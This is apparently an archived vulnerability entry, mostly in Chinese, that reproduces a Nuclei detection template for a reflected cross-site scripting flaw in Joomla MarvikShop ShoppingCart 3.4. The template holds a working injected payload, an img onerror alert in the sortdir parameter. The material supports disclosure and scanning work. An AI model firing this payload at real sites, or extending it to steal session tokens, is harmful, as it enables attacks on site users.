---
title: 'joomla-marvikshop-xss: Joomla MarvikShop ShoppingCart 3.4 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: joomla
product: Joomla MarvikShop ShoppingCart 3.4
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-marvikshop-xss.yaml
biupoc_url: https://poc.biu.life/ti/X2lMR1edwSPgxEiZguhqCE87n3mbQRHGK_NoH1c7Y3SITQY0A3QruxZKlwH3BlA38lZqjSP_V8Xr-NzahK1iVjedbqbqWH1cWtjkvPDIVZ7vcMDHgSpvB4sOtMFN
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_marvikshop_xss/
- https://www.marvikshop.com/en/forum-en/16-bug-report-and-feature-request-s/1976-joomla-marvikshop-shoppingcart-3-4-cross-site-scripting.html
- https://www.anc.ad/joomla-marvikshop-extension-for-joomla-sortdir-limitstart-limit-cross-site-scripting/
- https://vulners.com/zdt/1337DAY-ID-38020
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_marvikshop_sqli/
---

# joomla-marvikshop-xss: Joomla MarvikShop ShoppingCart 3.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/X2lMR1edwSPgxEiZguhqCE87n3mbQRHGK_NoH1c7Y3SITQY0A3QruxZKlwH3BlA38lZqjSP_V8Xr-NzahK1iVjedbqbqWH1cWtjkvPDIVZ7vcMDHgSpvB4sOtMFN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Joomla MarvikShop ShoppingCart 3.4
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla MarvikShop ShoppingCart 3.4 is vulnerable to reflected xss where attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.

## PoC

```yaml
id: joomla-marvikshop-xss

info:
  name: Joomla MarvikShop ShoppingCart 3.4 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Joomla MarvikShop ShoppingCart 3.4 is vulnerable to reflected xss where attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.
  reference:
    - https://packetstormsecurity.com/files/168598/Joomla-MarvikShop-ShoppingCart-3.4-Cross-Site-Scripting.html
    - https://cxsecurity.com/issue/WLB-2022100015
    - https://extensions.joomla.org/
  classification:
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.component:"Joomla"
  tags: packetstorm,joomla,marvikshop,xss,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?option=com_oscommerce&osMod=mshop_pl_src&manufacturers_id=7&sort=products_sort_order&page=index.php&format=xml&task=showproducts&view=med&sort=latest&sortdir=descgt5po%3Cimg%20src=a%20onerror=alert(document.domain)%3Evh217"

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "<img src=a onerror=alert(document.domain)>") && contains(body, "TEP STOP")'
          - 'contains(content_type, "text/html")'
        condition: and
# digest: 490a00463044022038bc9e4c8ac2c72d5e8593420b8f8134096e85be9d0b63d8227b8b6470ec8fd902205323282ead1a174ce3c1c142ba7c3cf4904f8e63f6baa7532d3ff4fec41ac56b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-marvikshop-xss-joomla-marvikshop-shoppingcart-3-4-cross-site-scripting.yaml`](../../pocs/2025/2025_joomla-marvikshop-xss-joomla-marvikshop-shoppingcart-3-4-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-marvikshop-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_marvikshop_xss/
- https://www.marvikshop.com/en/forum-en/16-bug-report-and-feature-request-s/1976-joomla-marvikshop-shoppingcart-3-4-cross-site-scripting.html
- https://www.anc.ad/joomla-marvikshop-extension-for-joomla-sortdir-limitstart-limit-cross-site-scripting/
- https://vulners.com/zdt/1337DAY-ID-38020
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_marvikshop_sqli/
